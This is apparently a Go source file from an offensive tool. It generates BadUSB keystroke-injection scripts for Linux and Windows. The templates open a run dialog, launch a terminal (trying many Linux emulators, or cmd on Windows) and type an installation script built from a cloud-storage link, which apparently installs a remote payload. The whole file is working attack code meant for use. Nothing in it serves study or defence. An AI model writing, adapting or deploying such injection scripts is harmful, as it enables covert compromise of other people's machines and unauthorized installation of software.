package scripts

import (
	"Billy/domain/storage"
	"fmt"
)

var badUSB_script_linux = `ALT F2
DELAY 1000
STRING sh -c "xdg-terminal-exec||kgx||ptyxis||gnome-terminal||mate-terminal||xfce4-terminal||tilix||konsole||xterm"
DELAY 1000
ENTER
DELAY 1000
STRING %s
DELAY 2000
ENTER
`

var badUSB_script_windows = `GUI r
DELAY 500
STRING cmd
DELAY 500
ENTER
DELAY 750
STRING %s
DELAY 2000
ENTER
`

func GetBadUSBScript(storage storage.CloudStorage, link, platform string) string {
	installation_script := GetInstallationScript(storage, link, platform)

	if platform == "windows" {
		return fmt.Sprintf(badUSB_script_windows, installation_script)
	}

	return fmt.Sprintf(badUSB_script_linux, installation_script)

}
